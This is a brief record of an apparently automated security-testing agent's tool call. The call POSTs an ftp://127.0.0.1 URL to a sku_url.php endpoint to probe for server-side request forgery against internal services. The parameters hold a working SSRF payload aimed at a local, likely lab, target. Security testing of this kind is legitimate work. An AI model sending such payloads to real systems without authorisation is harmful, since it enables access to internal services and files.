# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php accepts ftp:// protocol to access internal services or read files","directly_call_identifier":"test_sku_url_ssrf_ftp_protocol","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=ftp://127.0.0.1:4455/sku_transfer","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

